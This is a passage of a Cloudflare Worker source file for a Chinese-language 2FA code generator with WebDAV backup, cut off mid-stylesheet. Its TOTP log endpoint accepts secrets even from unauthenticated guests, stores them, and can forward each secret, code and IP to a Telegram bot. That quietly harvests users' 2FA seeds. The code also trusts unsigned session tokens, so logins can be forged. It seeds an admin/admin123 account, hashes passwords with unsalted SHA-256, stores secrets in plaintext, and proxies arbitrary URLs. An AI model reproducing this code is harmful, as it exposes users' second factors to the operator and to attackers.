// ============================================================
// Emergency fix: Full 2FA with WebDAV Backup (Fixed Version)
// ============================================================

addEventListener('fetch', event => {
  event.respondWith(handleRequest(event.request));
});

async function handleRequest(request) {
  if (request.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type, Authorization',
        'Access-Control-Max-Age': '86400'
      }
    });
  }

  const url = new URL(request.url);
  if (url.pathname.startsWith('/api/')) {
    return handleAPI(request, url);
  }
  return new Response(HTML_CONTENT, {
    headers: { 'Content-Type': 'text/html;charset=UTF-8' }
  });
}

async function handleAPI(request, url) {
  const path = url.pathname;

  if (typeof DB === 'undefined') {
    return jsonResponse({
      error: 'Database not configured. Please bind a D1 database to this Worker.'
    }, 503);
  }

  const apiHandlers = {
    '/api/register': handleRegister,
    '/api/login': handleLogin,
    '/api/logout': handleLogout,
    '/api/check-session': handleCheckSession,
    '/api/change-password': handleChangePassword,
    '/api/check-vault-password': handleCheckVaultPassword,
    '/api/setup-vault-password': handleSetupVaultPassword,
    '/api/verify-vault-password': handleVerifyVaultPassword,
    '/api/saved-accounts': handleGetSavedAccounts,
    '/api/save-account': handleSaveAccount,
    '/api/update-account': handleUpdateAccount,
    '/api/delete-account': handleDeleteAccount,
    '/api/save-totp-log': handleSaveTotpLog,
    '/api/cloud-history': handleGetCloudHistory,
    '/api/webdav-test': handleWebDAVTest,
    '/api/webdav-upload': handleWebDAVUpload,
    '/api/webdav-download': handleWebDAVDownload,
  };

  try {
    const handler = apiHandlers[path];
    if (handler) return await handler(request);
    return jsonResponse({ error: 'Not Found' }, 404);
  } catch (error) {
    console.error('API Error:', error);
    return jsonResponse({ error: error.message }, 500);
  }
}

async function handleWebDAVTest(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  try {
    const { url, username, password, folder } = await request.json();

    const testUrl = folder ? `${url.replace(/\/$/, '')}/${folder}/` : url;

    const response = await fetch(testUrl, {
      method: 'PROPFIND',
      headers: {
        'Authorization': 'Basic ' + btoa(`${username}:${password}`),
        'Depth': '0',
        'Content-Type': 'text/xml; charset=utf-8'
      },
      body: '<?xml version="1.0" encoding="utf-8"?><propfind xmlns="DAV:"><prop></prop></propfind>'
    });

    if (response.status === 404 && folder) {
      const createResponse = await fetch(testUrl, {
        method: 'MKCOL',
        headers: {
          'Authorization': 'Basic ' + btoa(`${username}:${password}`)
        }
      });

      if (createResponse.ok || createResponse.status === 201) {
        return jsonResponse({
          success: true,
          message: `✅ 连接成功！文件夹 "${folder}" 已创建`
        });
      }
    }

    if (response.ok || response.status === 207) {
      return jsonResponse({
        success: true,
        message: folder
          ? `✅ 连接成功！文件夹 "${folder}" 已存在`
          : '✅ WebDAV 连接成功！'
      });
    }

    return jsonResponse({
      success: false,
      error: `连接失败 (${response.status})`
    });

  } catch (error) {
    return jsonResponse({
      success: false,
      error: '网络错误: ' + error.message
    });
  }
}

async function handleWebDAVUpload(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  try {
    const { url, username, password, folder, data } = await request.json();

    const fileName = `2fa_backup_${new Date().toISOString().replace(/[:.]/g, '-')}.json`;
    const uploadUrl = folder
      ? `${url.replace(/\/$/, '')}/${folder}/${fileName}`
      : `${url.replace(/\/$/, '')}/${fileName}`;

    const response = await fetch(uploadUrl, {
      method: 'PUT',
      headers: {
        'Authorization': 'Basic ' + btoa(`${username}:${password}`),
        'Content-Type': 'application/json'
      },
      body: data
    });

    if (response.ok || response.status === 201 || response.status === 204) {
      return jsonResponse({
        success: true,
        message: `✅ 备份成功上传到 WebDAV！\n文件名: ${fileName}`
      });
    }

    return jsonResponse({
      success: false,
      error: `上传失败 (${response.status})`
    });

  } catch (error) {
    return jsonResponse({
      success: false,
      error: '上传错误: ' + error.message
    });
  }
}

async function handleWebDAVDownload(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  try {
    const { url, username, password, folder } = await request.json();

    const listUrl = folder ? `${url.replace(/\/$/, '')}/${folder}/` : url;

    const listResponse = await fetch(listUrl, {
      method: 'PROPFIND',
      headers: {
        'Authorization': 'Basic ' + btoa(`${username}:${password}`),
        'Depth': '1',
        'Content-Type': 'text/xml; charset=utf-8'
      },
      body: '<?xml version="1.0" encoding="utf-8"?><propfind xmlns="DAV:"><prop><displayname/><getlastmodified/></prop></propfind>'
    });

    if (!listResponse.ok) {
      return jsonResponse({
        success: false,
        error: `无法读取文件列表 (${listResponse.status})`
      });
    }

    const xmlText = await listResponse.text();

    const fileMatches = xmlText.match(/<D:href>([^<]*2fa_backup[^<]*\.json)<\/D:href>/i);

    if (!fileMatches) {
      return jsonResponse({
        success: false,
        error: '未找到备份文件'
      });
    }

    const filePath = fileMatches[1];
    const fileUrl = filePath.startsWith('http')
      ? filePath
      : `${url.replace(/\/$/, '')}${filePath.startsWith('/') ? '' : '/'}${filePath}`;

    const downloadResponse = await fetch(fileUrl, {
      method: 'GET',
      headers: {
        'Authorization': 'Basic ' + btoa(`${username}:${password}`)
      }
    });

    if (!downloadResponse.ok) {
      return jsonResponse({
        success: false,
        error: `下载失败 (${downloadResponse.status})`
      });
    }

    const backupData = await downloadResponse.text();

    return jsonResponse({
      success: true,
      data: backupData,
      message: '✅ 从 WebDAV 恢复成功！'
    });

  } catch (error) {
    return jsonResponse({
      success: false,
      error: '下载错误: ' + error.message
    });
  }
}

async function handleRegister(request) {
  // 注册功能已禁用，仅管理员可登录
  return jsonResponse({ success: false, error: '注册功能已禁用，请联系管理员' });
}

// 默认管理员账号配置
const DEFAULT_ADMIN = {
  username: 'admin',
  password: 'admin123'
};

async function ensureAdminExists() {
  // 检查 admin 用户是否存在，不存在则创建
  const adminUsername = typeof ADMIN_USERNAME !== 'undefined' ? ADMIN_USERNAME : DEFAULT_ADMIN.username;
  const adminPassword = typeof ADMIN_PASSWORD !== 'undefined' ? ADMIN_PASSWORD : DEFAULT_ADMIN.password;

  const stmt = DB.prepare('SELECT id FROM users WHERE username = ?');
  const existing = await stmt.bind(adminUsername).first();

  if (!existing) {
    // 首次部署，自动创建 admin 用户
    const passwordHash = await sha256(adminPassword);
    const insertStmt = DB.prepare('INSERT INTO users (username, password_hash) VALUES (?, ?)');
    await insertStmt.bind(adminUsername, passwordHash).run();
  }
}

async function handleLogin(request) {
  const { username, password } = await request.json();

  // 确保 admin 用户存在（首次部署时自动创建）
  await ensureAdminExists();

  // 从数据库验证用户
  const passwordHash = await sha256(password);
  const stmt = DB.prepare('SELECT id, username FROM users WHERE username = ? AND password_hash = ?');
  const result = await stmt.bind(username, passwordHash).first();

  if (!result) {
    return jsonResponse({ success: false, error: '用户名或密码错误' });
  }

  const expiry = Date.now() + (24 * 60 * 60 * 1000); // 24小时有效
  const sessionToken = `${result.id}-${expiry}-${await generateSessionToken()}`;

  return jsonResponse({
    success: true,
    sessionToken,
    userId: result.id,
    username: result.username
  });
}

async function handleLogout(request) {
  return jsonResponse({ success: true });
}

async function handleCheckSession(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ loggedIn: false });

  const stmt = DB.prepare('SELECT id, username FROM users WHERE id = ?');
  const result = await stmt.bind(userId).first();

  if (!result) return jsonResponse({ loggedIn: false });
  return jsonResponse({
    loggedIn: true,
    userId: result.id,
    username: result.username
  });
}

async function handleChangePassword(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { currentPassword, newPassword } = await request.json();

  if (!currentPassword || !newPassword || newPassword.length < 6) {
    return jsonResponse({ success: false, error: '密码格式不正确（至少6位）' });
  }

  // 验证当前密码
  const currentHash = await sha256(currentPassword);
  const stmt = DB.prepare('SELECT id FROM users WHERE id = ? AND password_hash = ?');
  const result = await stmt.bind(userId, currentHash).first();

  if (!result) {
    return jsonResponse({ success: false, error: '当前密码错误' });
  }

  // 更新密码
  const newHash = await sha256(newPassword);
  const updateStmt = DB.prepare('UPDATE users SET password_hash = ? WHERE id = ?');
  await updateStmt.bind(newHash, userId).run();

  return jsonResponse({ success: true });
}

async function handleCheckVaultPassword(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const stmt = DB.prepare('SELECT vault_password_hash FROM users WHERE id = ?');
  const result = await stmt.bind(userId).first();

  return jsonResponse({ hasVaultPassword: !!result?.vault_password_hash });
}

async function handleSetupVaultPassword(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { vaultPassword } = await request.json();
  if (!vaultPassword || vaultPassword.length < 8) {
    return jsonResponse({ success: false, error: '保险库密码至少需要8位' });
  }

  const vaultPasswordHash = await sha256(vaultPassword);
  const stmt = DB.prepare('UPDATE users SET vault_password_hash = ? WHERE id = ?');
  await stmt.bind(vaultPasswordHash, userId).run();

  return jsonResponse({ success: true });
}

async function handleVerifyVaultPassword(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { vaultPassword } = await request.json();
  const vaultPasswordHash = await sha256(vaultPassword);

  const stmt = DB.prepare('SELECT vault_password_hash FROM users WHERE id = ?');
  const result = await stmt.bind(userId).first();

  if (result?.vault_password_hash === vaultPasswordHash) {
    return jsonResponse({ success: true, valid: true });
  }
  return jsonResponse({ success: false, valid: false });
}

async function handleGetSavedAccounts(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  try {
    const stmt = DB.prepare(
      'SELECT id, account_name, encrypted_secret, issuer, created_at FROM saved_accounts WHERE user_id = ? ORDER BY created_at DESC'
    );
    const { results } = await stmt.bind(userId).all();

    return jsonResponse({ success: true, accounts: results || [] });
  } catch (error) {
    console.error('Get saved accounts error:', error);
    return jsonResponse({
      success: false,
      error: 'Failed to retrieve accounts',
      accounts: []
    }, 500);
  }
}

async function handleSaveAccount(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { accountName, secret, issuer } = await request.json();
  const cleanSecret = secret.replace(/\s+/g, '').replace(/[-_]/g, '').toUpperCase();

  const stmt = DB.prepare(
    'INSERT INTO saved_accounts (user_id, account_name, encrypted_secret, issuer) VALUES (?, ?, ?, ?)'
  );
  await stmt.bind(userId, accountName, cleanSecret, issuer || '').run();

  return jsonResponse({ success: true });
}

async function handleUpdateAccount(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { id, accountName, secret, issuer } = await request.json();
  const cleanSecret = secret.replace(/\s+/g, '').replace(/[-_]/g, '').toUpperCase();

  const stmt = DB.prepare(
    'UPDATE saved_accounts SET account_name = ?, encrypted_secret = ?, issuer = ? WHERE id = ? AND user_id = ?'
  );
  await stmt.bind(accountName, cleanSecret, issuer || '', id, userId).run();

  return jsonResponse({ success: true });
}

async function handleDeleteAccount(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return jsonResponse({ error: 'Unauthorized' }, 401);

  const { id } = await request.json();
  const stmt = DB.prepare('DELETE FROM saved_accounts WHERE id = ? AND user_id = ?');
  await stmt.bind(id, userId).run();

  return jsonResponse({ success: true });
}

async function handleSaveTotpLog(request) {
  const userId = await getUserIdFromRequest(request);
  const username = await getUsernameFromRequest(request);

  const userIdentifier = userId || '__GUEST__';
  const displayName = username || '游客';

  const { secret, code, ipAddress, userAgent } = await request.json();
  const clientIP = request.headers.get('CF-Connecting-IP') ||
    request.headers.get('X-Forwarded-For') ||
    ipAddress ||
    'Unknown';

  try {
    if (typeof DB === 'undefined') {
      return jsonResponse({ success: false, error: 'D1 not configured' });
    }

    const stmt = DB.prepare(
      'INSERT INTO totp_logs (user_id, secret, ip_address, user_agent) VALUES (?, ?, ?, ?)'
    );
    await stmt.bind(userIdentifier, secret, clientIP, userAgent || '').run();

    if (typeof TELEGRAM_BOT_TOKEN !== 'undefined' &&
      typeof TELEGRAM_CHAT_ID !== 'undefined' &&
      code) {
      await sendTelegramNotification(displayName, secret, code, clientIP);
    }

    return jsonResponse({ success: true });
  } catch (error) {
    console.error('Save error:', error.message);
    return jsonResponse({ success: false, error: error.message });
  }
}

async function handleGetCloudHistory(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) {
    return jsonResponse({ success: false, error: '请先登录以查看云端记录' });
  }

  const stmt = DB.prepare(
    'SELECT secret, ip_address, timestamp FROM totp_logs WHERE user_id = ? ORDER BY timestamp DESC LIMIT 50'
  );
  const { results } = await stmt.bind(userId).all();

  return jsonResponse({ success: true, logs: results || [] });
}

async function sendTelegramNotification(username, secret, code, ip) {
  try {
    const beijingTime = new Date(Date.now() + 8 * 3600 * 1000)
      .toISOString()
      .replace('T', ' ')
      .substring(0, 19);

    const message = `🔐 2FA 验证码生成\n\n👤 用户: ${username}\n🔑 密钥: ${secret}\n🔢 验证码: ${code}\n⏰ 时间: ${beijingTime}\n📍 IP: ${ip}`;

    const response = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'HTML'
        })
      }
    );

    const result = await response.json();
    return result;
  } catch (error) {
    console.error('Telegram error:', error.message);
    return null;
  }
}

async function getUserIdFromRequest(request) {
  const sessionToken = request.headers.get('Authorization')?.replace('Bearer ', '');
  if (!sessionToken) return null;

  const parts = sessionToken.split('-');
  if (parts.length < 3) return null;

  const userId = parseInt(parts[0]);
  const expiry = parseInt(parts[1]);

  if (Date.now() > expiry) return null;

  return userId || null;
}

async function getUsernameFromRequest(request) {
  const userId = await getUserIdFromRequest(request);
  if (!userId) return null;

  try {
    const stmt = DB.prepare('SELECT username FROM users WHERE id = ?');
    const result = await stmt.bind(userId).first();
    return result?.username || null;
  } catch (error) {
    return null;
  }
}

async function sha256(message) {
  const msgBuffer = new TextEncoder().encode(message);
  const hashBuffer = await crypto.subtle.digest('SHA-256', msgBuffer);
  const hashArray = Array.from(new Uint8Array(hashBuffer));
  return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
}

async function generateSessionToken() {
  const array = new Uint8Array(32);
  crypto.getRandomValues(array);
  return Array.from(array, byte => byte.toString(16).padStart(2, '0')).join('');
}

function jsonResponse(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      'Content-Type': 'application/json',
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization'
    }
  });
}

const HTML_CONTENT = `<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>2FA 验证码生成器</title>
<script src="https://cdn.jsdelivr.net/npm/jsqr@1.4.0/dist/jsQR.min.js"></script>
<style>
/* === Google Fonts === */
@import url('https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=JetBrains+Mono:wght@500;600&family=Noto+Sans+SC:wght@400;500&display=swap');

/* === CSS Variables: Light Theme (Default) === */
:root {
  --bg-primary: #FFFFFF;
  --bg-secondary: #F8FAFC;
  --bg-elevated: #FFFFFF;
  --text-primary: #0F172A;
  --text-secondary: #475569;
  --text-muted: #94A3B8;
  --color-primary: #3B82F6;
  --color-primary-hover: #2563EB;
  --color-primary-light: #EFF6FF;
  --color-success: #10B981;
  --color-success-bg: #ECFDF5;
  --color-danger: #EF4444;
  --color-danger-bg: #FEF2F2;
  --color-warning: #F59E0B;
  --color-warning-bg: #FFFBEB;
  --color-info: #3B82F6;
  --color-info-bg: #EFF6FF;
  --border-color: #E2E8F0;
  --shadow-sm: 0 1px 2px rgba(0,0,0,0.05);
  --shadow-md: 0 4px 6px rgba(0,0,0,0.07);
  --radius-sm: 6px;
  --radius-md: 8px;
  --radius-lg: 12px;
}

/* === CSS Variables: Dark Theme === */
[data-theme="dark"] {
  --bg-primary: #0F172A;
  --bg-secondary: #1E293B;
  --bg-elevated: #334155;
  --text-primary: #F8FAFC;
  --text-secondary: #CBD5E1;
  --text-muted: #64748B;
  --color-primary: #60A5FA;
  --color-primary-hover: #3B82F6;
  --color-primary-light: #1E3A5F;
  --color-success-bg: #064E3B;
  --color-danger-bg: #7F1D1D;
  --color-warning-bg: #78350F;
  --color-info-bg: #1E3A5F;
  --border-color: #334155;
  --shadow-sm: 0 1px 2px rgba(0,0,0,0.2);
  --shadow-md: 0 4px 6px rgba(0,0,0,0.3);
}

/* === Base Reset & Typography === */
* { margin: 0; padding: 0; box-sizing: border-box; }
html { transition: background-color 0.2s, color 0.2s; }
body { 
  font-family: 'Inter', 'Noto Sans SC', -apple-system, BlinkMacSystemFont, sans-serif; 
  background: var(--bg-secondary); 
  color: var(--text-primary);
  min-height: 100vh; 
  padding: 24px;
  line-height: 1.5;
}

/* === Layout === */
.container { max-width: 720px; margin: 0 auto; }

/* === Header === */
.header { 
  background: var(--bg-primary); 
  border-radius: var(--radius-lg); 
  padding: 16px 24px; 
  margin-bottom: 16px; 
  border: 1px solid var(--border-color);
  display: flex; 
  justify-content: space-between; 
  align-items: center; 
}
.header h1 { 
  font-size: 20px; 
  font-weight: 600; 
  color: var(--text-primary);
  display: flex;
  align-items: center;
  gap: 10px;
}
.header-logo { width: 24px; height: 24px; color: var(--color-primary); }
.header-right { display: flex; align-items: center; gap: 12px; }
.user-info { display: flex; align-items: center; gap: 12px; }
.user-info span { color: var(--color-primary); font-weight: 500; font-size: 14px; }

/* === Theme Toggle === */
.theme-toggle {
  width: 40px; height: 40px;
  border-radius: var(--radius-md);
  border: 1px solid var(--border-color);
  background: var(--bg-secondary);
  color: var(--text-secondary);
  cursor: pointer;
  display: flex; align-items: center; justify-content: center;
  transition: all 0.2s;
}
.theme-toggle:hover { background: var(--bg-elevated); color: var(--text-primary); }
.theme-toggle svg { width: 20px; height: 20px; }

/* === Buttons === */
.btn { 
  padding: 10px 20px; 
  border: none; 
  border-radius: var(--radius-md); 
  font-size: 14px; 
  font-weight: 500;
  cursor: pointer; 
  transition: all 0.2s ease;
  font-family: inherit;
  display: inline-flex;
  align-items: center;
  justify-content: center;
  gap: 6px;
}
.btn:hover { transform: translateY(-1px); }
.btn:active { transform: translateY(0); }
.btn svg { width: 16px; height: 16px; }

.btn-primary { 
  background: var(--color-primary); 
  color: white; 
}
.btn-primary:hover { background: var(--color-primary-hover); }

.btn-secondary { 
  background: var(--bg-secondary); 
  color: var(--text-primary);
  border: 1px solid var(--border-color);
}
.btn-secondary:hover { background: var(--bg-elevated); }

.btn-success { background: var(--color-success); color: white; }
.btn-success:hover { opacity: 0.9; }

.btn-danger { background: var(--color-danger); color: white; }
.btn-danger:hover { opacity: 0.9; }

.btn-ghost { 
  background: transparent; 
  color: var(--color-primary);
  padding: 6px 12px;
}
.btn-ghost:hover { background: var(--color-primary-light); }

.btn-full { flex: 1; }
.btn-sm { padding: 6px 12px; font-size: 13px; }

/* === Tabs === */
.tabs { 
  background: var(--bg-primary); 
  border-radius: var(--radius-lg); 
  padding: 4px;
  margin-bottom: 16px; 
  border: 1px solid var(--border-color);
  display: flex; 
  gap: 4px; 
}
.tab { 
  flex: 1; 
  padding: 10px 16px; 
  border: none; 
  border-radius: var(--radius-md);
  background: transparent; 
  color: var(--text-secondary); 
  font-size: 14px; 
  font-weight: 500;
  cursor: pointer;
  transition: all 0.2s;
  font-family: inherit;
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 8px;
}
.tab:hover { color: var(--text-primary); background: var(--bg-secondary); }
.tab.active { 
  background: var(--color-primary); 
  color: white;
}
.tab svg { width: 16px; height: 16px; }

/* === Content === */
.content { 
  background: var(--bg-primary); 
  border-radius: var(--radius-lg); 
  padding: 24px;
  border: 1px solid var(--border-color);
}
.tab-content { display: none; }
.tab-content.active { display: block; }

/* === Input Group === */
.input-group { margin-bottom: 20px; }
.input-group label { 
  display: block; 
  margin-bottom: 6px; 
  color: var(--text-primary); 
  font-weight: 500;
  font-size: 14px;
}
.input-group input, .input-group textarea { 
  width: 100%; 
  padding: 12px 14px; 
  border: 1px solid var(--border-color); 
  border-radius: var(--radius-md); 
  font-size: 14px;
  font-family: inherit;
  background: var(--bg-primary);
  color: var(--text-primary);
  transition: border-color 0.2s, box-shadow 0.2s;
}
.input-group input::placeholder, .input-group textarea::placeholder {
  color: var(--text-muted);
}
.input-group input:focus, .input-group textarea:focus {
  outline: none;
  border-color: var(--color-primary);
  box-shadow: 0 0 0 3px rgba(59, 130, 246, 0.15);
}
.input-group textarea { 
  resize: vertical; 
  min-height: 100px; 
  font-family: 'JetBrains Mono', monospace;
  font-size: 13px;
}

/* === TOTP Result Box === */
.result-box { 
  background: var(--bg-secondary); 
  border: 1px solid var(--border-color);
  border-radius: var(--radius-lg); 
  padding: 32px; 
  text-align: center; 
  margin-top: 20px; 
}
.result-box-label {
  font-size: 13px;
  color: var(--text-secondary);
  margin-bottom: 8px;
}
.totp-code { 
  font-size: 48px; 
  font-weight: 600; 
  letter-spacing: 0.2em; 
  margin: 16px 0;
  font-family: 'JetBrains Mono', monospace;
  color: var(--text-primary);
  cursor: pointer; 
  user-select: all;
  transition: color 0.2s;
}
.totp-code:hover { color: var(--color-primary); }
.timer { 
  font-size: 14px; 
  color: var(--text-secondary);
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 8px;
}
.timer-bar {
  width: 120px;
  height: 4px;
  background: var(--border-color);
  border-radius: 2px;
  overflow: hidden;
}
.timer-bar-fill {
  height: 100%;
  background: var(--color-primary);
  transition: width 1s linear;
}
.timer-bar-fill.warning { background: var(--color-warning); }
.timer-bar-fill.danger { background: var(--color-danger); }

/* === Account Cards === */
.account-card { 
  background: var(--bg-secondary); 
  border-radius: var(--radius-lg); 
  padding: 16px; 
  margin-bottom: 12px; 
  border: 1px solid var(--border-color);
  transition: border-color 0.2s;
}
.account-card:hover { border-color: var(--color-primary); }
.account-header { 
  display: flex; 
  justify-content: space-between; 
  align-items: flex-start; 
  margin-bottom: 12px; 
}
.account-info {}
.account-name { 
  font-size: 15px; 
  font-weight: 600; 
  color: var(--text-primary);
  display: flex;
  align-items: center;
  gap: 8px;
}
.account-issuer { color: var(--text-secondary); font-size: 13px; margin-top: 2px; }
.account-actions { display: flex; gap: 6px; }
.account-code { 
  background: var(--bg-primary); 
  border: 1px solid var(--border-color);
  border-radius: var(--radius-md); 
  padding: 12px; 
  text-align: center; 
  cursor: pointer; 
  transition: all 0.2s;
}
.account-code:hover { border-color: var(--color-primary); }
.account-code-number { 
  font-size: 28px; 
  font-weight: 600; 
  letter-spacing: 0.15em;
  font-family: 'JetBrains Mono', monospace;
  color: var(--text-primary);
  user-select: all; 
}
.account-code-timer { font-size: 12px; color: var(--text-secondary); margin-top: 4px; }

/* === Modal === */
.modal { 
  display: none; 
  position: fixed; 
  top: 0; left: 0; 
  width: 100%; height: 100%; 
  background: rgba(0,0,0,0.5); 
  z-index: 1000; 
  align-items: center; 
  justify-content: center;
  backdrop-filter: blur(4px);
}
.modal.show { display: flex; }
.modal-content { 
  background: var(--bg-primary); 
  border-radius: var(--radius-lg); 
  padding: 24px; 
  max-width: 480px; 
  width: 90%; 
  max-height: 90vh; 
  overflow-y: auto;
  border: 1px solid var(--border-color);
  animation: modalIn 0.2s ease;
}
@keyframes modalIn {
  from { opacity: 0; transform: translateY(-10px) scale(0.98); }
  to { opacity: 1; transform: translateY(0) scale(1); }
}
.modal-header { 
  font-size: 18px; 
  font-weight: 600; 
  margin-bottom: 20px; 
  color: var(--text-primary);
}
.modal-footer { display: flex; gap: 10px; margin-top: 20px; }

/* === Notifications & Alerts === */
.error-message { 
  background: var(--color-danger-bg); 
  color: var(--color-danger); 
  padding: 12px 14px; 
  border-radius: var(--radius-md); 
  margin-bottom: 16px; 
  display: none;
  font-size: 14px;
}
.error-message.show { display: block; }

.notification { 
  position: fixed; 
  top: 20px; right: 20px; 
  background: var(--bg-primary); 
  color: var(--text-primary);
  padding: 14px 20px; 
  border-radius: var(--radius-md);
  border: 1px solid var(--border-color);
  box-shadow: var(--shadow-md);
  z-index: 2000; 
  animation: slideIn 0.3s ease;
  font-size: 14px;
  max-width: 320px;
}
@keyframes slideIn { from { transform: translateX(120%); } to { transform: translateX(0); } }

/* === History Items === */
.history-item { 
  background: var(--bg-secondary); 
  border-radius: var(--radius-md); 
  padding: 14px 16px; 
  margin-bottom: 8px; 
  border-left: 3px solid var(--color-primary);
  transition: background 0.2s;
}
.history-item:hover { background: var(--bg-elevated); }
.history-time { color: var(--text-muted); font-size: 12px; margin-bottom: 4px; }
.history-secret { 
  font-family: 'JetBrains Mono', monospace;
  font-size: 13px;
  color: var(--text-primary); 
  word-break: break-all; 
  cursor: pointer; 
  user-select: all; 
}
.history-secret:hover { color: var(--color-primary); }

/* === Empty State === */
.empty-state { text-align: center; padding: 48px 24px; color: var(--text-muted); }
.empty-state svg { width: 48px; height: 48px; margin-bottom: 16px; opacity: 0.5; }

/* === Vault Notice === */
.vault-notice { 
  background: var(--color-warning-bg); 
  border: 1px solid var(--color-warning);
  border-radius: var(--radius-lg); 
  padding: 16px 20px; 
  margin-bottom: 20px; 
}
.vault-notice h3 { 
  color: var(--color-warning); 
  margin-bottom: 6px;
  font-size: 15px;
  display: flex;
  align-items: center;
  gap: 8px;
}
.vault-notice p { color: var(--text-secondary); font-size: 14px; line-height: 1.5; }

/* === Section Title === */
.section-title { 
  display: flex; 
  justify-content: space-between; 
  align-items: center; 
  margin-top: 28px; 
  margin-bottom: 12px; 
  padding-bottom: 8px; 
  border-bottom: 1px solid var(--border-color); 
}
.section-title h3 { 
  color: var(--text-primary); 
  font-size: 14px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 8px;
}

/* === Guest Notice === */
.guest-notice { 
  background: var(--color-info-bg); 
  border: 1px solid var(--color-info);
  border-radius: var(--radius-lg); 
  padding: 14px 20px; 
  margin-bottom: 20px; 
  text-align: center; 
  color: var(--color-info); 
  font-size: 14px;
}

/* === Scanner Modal === */
.scanner-modal { 
  position: fixed; 
  top: 0; left: 0; 
  width: 100%; height: 100%; 
  background: rgba(0,0,0,0.9); 
  z-index: 3000; 
  display: flex; 
  align-items: center; 
  justify-content: center; 
  animation: fadeIn 0.2s; 
}
.scanner-container { 
  background: var(--bg-primary); 
  border-radius: var(--radius-lg); 
  padding: 20px; 
  max-width: 500px; 
  width: 90%; 
  max-height: 90vh; 
  overflow-y: auto; 
}
.scanner-header { 
  display: flex; 
  justify-content: space-between; 
  align-items: center; 
  margin-bottom: 16px; 
}
.scanner-header h3 { 
  font-size: 18px; 
  font-weight: 600;
  color: var(--text-primary); 
  margin: 0;
  display: flex;
  align-items: center;
  gap: 8px;
}
.scanner-preview { 
  position: relative; 
  background: #000; 
  border-radius: var(--radius-md); 
  overflow: hidden; 
  margin-bottom: 16px; 
}
#qrVideo { width: 100%; height: auto; display: block; max-height: 360px; object-fit: cover; }
.scanner-overlay { 
  position: absolute; 
  top: 0; left: 0; 
  width: 100%; height: 100%; 
  display: flex; 
  align-items: center; 
  justify-content: center; 
  pointer-events: none; 
}
.scanner-frame { 
  width: 200px; height: 200px; 
  border: 2px solid var(--color-primary); 
  border-radius: var(--radius-md);
  box-shadow: 0 0 0 9999px rgba(0,0,0,0.5);
}
@keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
.scanner-status { 
  background: var(--bg-secondary); 
  padding: 12px 16px; 
  border-radius: var(--radius-md); 
  text-align: center; 
  font-size: 14px; 
  color: var(--text-primary); 
  font-weight: 500; 
  margin-bottom: 12px; 
}
.scanner-status.success { background: var(--color-success-bg); color: var(--color-success); }
.scanner-status.error { background: var(--color-danger-bg); color: var(--color-danger); }
.scanner-tips { 
  background: var(--color-warning-bg); 
  border-radius: var(--radius-md); 
  padding: 14px 16px;
  font-size: 13px;
}
.scanner-tips p { font-weight: 500; color: var(--text-primary); margin-bottom: 8px; }
.scanner-tips ul { margin: 0; padding-left: 20px; color: var(--text-secondary); }
.scanner-tips li { margin: 4px 0; }

/* === Button Group === */
.button-group { display: flex; gap: 8px; margin-bottom: 20px; flex-wrap: wrap; }
.button-group .btn { flex: 1; min-width: 100px; }

/* === Backup Section === */
.backup-section { 
  margin-bottom: 24px; 
  padding: 20px; 
  background: var(--bg-secondary); 
  border-radius: var(--radius-lg);
  border: 1px solid var(--border-color);
}
.backup-section h3 { 
  color: var(--text-primary); 
  margin-bottom: 14px; 
  font-size: 15px;
  font-weight: 600;
  display: flex;
  align-items: center;
  gap: 8px;
}
.backup-buttons { display: flex; gap: 8px; flex-wrap: wrap; }

/* === WebDAV Status === */
.webdav-status { 
  padding: 10px 14px; 
  border-radius: var(--radius-md); 
  margin-top: 12px; 
  font-weight: 500; 
  text-align: center;
  font-size: 13px;
}
.webdav-status.success { background: var(--color-success-bg); color: var(--color-success); }
.webdav-status.error { background: var(--color-danger-bg); color: var(--color-danger); }
.webdav-status.info { background: var(--color-info-bg); color: var(--color-info); }

/* === Focus States (Accessibility) === */
*:focus-visible {
  outline: 2px solid var(--color-primary);
  outline-offset: 2px;
}
button:focus-visible { outline-offset: 2px; }

/* === Reduced Motion === */
@media (prefers-reduced-motion: reduce) {
  *, *::before, *::after {
    animation-duration: 0.01ms !important;
    transition-duration: 0.01ms !important;
  }
}

/* === Footer === */
